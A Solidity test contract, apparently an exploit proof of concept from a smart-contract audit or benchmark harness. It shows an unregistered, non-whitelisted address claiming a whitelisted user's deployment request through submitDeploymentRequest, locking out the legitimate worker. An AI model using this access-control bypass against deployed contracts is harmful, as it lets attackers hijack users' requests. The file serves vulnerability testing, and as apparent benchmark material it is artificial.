// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L13_r1 is ExhibitHarness {
    MockERC721 private nft;

    function exploit() internal override {
        address victim1 = address(0xB0B1);
        address victim2 = address(0xB0B2);
        address attacker = address(0xBAD);
        address legitWorker = address(0xC0FFEE);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        _whitelistWithNFT(victim1, 1);
        _whitelistWithNFT(victim2, 2);

        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        bytes32 req1 = _createWhitelistRequest(victim1, pid1, 1);
        bytes32 req2 = _createWhitelistRequest(victim2, pid2, 2);

        // Before attack: a registered legitimate worker can claim a fresh request.
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attacker is neither whitelisted nor a registered worker.
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0, "attacker unexpectedly registered");

        // Attack: unregistered, non-whitelisted attacker claims the whitelist user's request.
        vm.prank(attacker);
        bool ok = _bypass(
            "unregisteredWorkerClaimsWhitelistRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertTrue(ok, "bypass failed");

        (, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, attacker, "attacker not assigned as worker");

        // After attack: legitimate worker cannot claim the hijacked request.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertFalse(okAfter, "legit worker claimed after attack");

        _impact("token_decimals", 18);
    }

    function _whitelistWithNFT(address user, uint256 tokenId) private {
        nft.mint(user, tokenId);
        blueprint.addWhitelistAddress(user);
    }

    function _createWhitelistRequest(address user, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32 req)
    {
        vm.prank(user);
        req = blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "server", tokenId);
    }
}
